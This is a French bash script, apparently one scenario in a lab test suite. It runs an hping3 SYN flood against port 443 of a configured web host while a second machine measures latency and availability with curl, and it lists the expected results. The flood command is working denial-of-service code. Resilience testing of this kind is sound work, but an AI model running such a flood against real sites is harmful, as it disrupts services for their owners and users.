#!/usr/bin/env bash
# F2 – Inondation SYN et navigation simultanées (se lance sur DEUX machines en même temps).
# Usage :
#   ./f2_charge.sh attaque   (sur l'Attaquant, en root : inonde le site)
#   ./f2_charge.sh client    (sur le Client externe : mesure latence et disponibilité)
# Attendu A : latence en hausse.  Attendu B : latence mesurée, site disponible.
source "$(dirname "$0")/../config.sh"
ROLE="${1:-}"
case "$ROLE" in
  attaque)
    avertissement
    [ "$(id -u)" -eq 0 ] || { echo "Lancer en root (sudo)." >&2; exit 2; }
    DUREE="${DUREE:-20}"; PPS="${PPS:-1000}"
    hping3 -S -p 443 -i u$((1000000 / PPS)) -c $((DUREE * PPS)) "$WEB"
    ;;
  client)
    N="${N:-30}"; ech=0; tot=0
    for i in $(seq 1 "$N"); do
      r=$(curl -sk -o /dev/null --max-time 5 -w '%{http_code} %{time_total}' "https://$WEB/") || r="000 5"
      code=${r% *}; t=${r#* }
      [[ "$code" =~ ^[23] ]] || ech=$((ech + 1))
      tot=$(awk -v a="$tot" -v b="$t" 'BEGIN{print a+b}')
      sleep 0.5
    done
    awk -v t="$tot" -v n="$N" -v e="$ech" \
      'BEGIN{printf "requetes=%d echecs=%d latence_moyenne=%.3f s\n", n, e, t/n}'
    [ "$ech" -eq 0 ]
    ;;
  *) echo "Usage : $0 attaque|client" >&2; exit 2 ;;
esac
